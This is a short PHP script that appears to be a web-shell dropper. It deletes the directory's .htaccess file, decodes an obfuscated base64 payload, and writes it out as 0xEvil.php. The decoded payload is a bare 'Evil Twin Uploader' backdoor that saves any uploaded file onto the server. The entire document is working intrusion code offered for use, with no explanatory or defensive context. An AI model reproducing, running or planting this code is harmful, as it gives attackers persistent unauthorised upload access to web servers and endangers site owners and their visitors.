<?php
$eviltwin_hta = ".htaccess";
$eviltwin_path = getcwd();
if (!unlink($eviltwin_hta)) {
echo ("$eviltwin_path/0xEvil.php");}else {echo ("$eviltwin_path/0xEvil.php");}
$eviltwin_name = fopen("0xEvil.php", "w") or die("Unable to open file!");
$eviltwin_file = base64_decode("PD9waHAgZWNobyI8Yj5FdmlsIFR3aW4gVXBsb2FkZXIgKHd3dy5ldmlsdHcuaW4pPC9iPjxicj4iO2lmKCRfUE9TVCl7aWYoQGNvcHkoJF9GSUxFU1siMCJdWyJ0bXBfbmFtZSJdLCRfRklMRVNbIjAiXVsibmFtZSJdKSl7ZWNobyJCZXJoYXNpbCI7fWVsc2V7ZWNobyJHYWsgQmVyaGFzaWwiO319ZWxzZXtlY2hvIjxmb3JtIG1ldGhvZD1wb3N0IGVuY3R5cGU9bXVsdGlwYXJ0L2Zvcm0tZGF0YT48aW5wdXQgdHlwZT1maWxlIG5hbWU9MD48aW5wdXQgbmFtZT0wIHR5cGU9c3VibWl0IHZhbHVlPUdvIT4iO30/Pg==");
fwrite($eviltwin_name, $eviltwin_file);
fclose($eviltwin_name);
?>
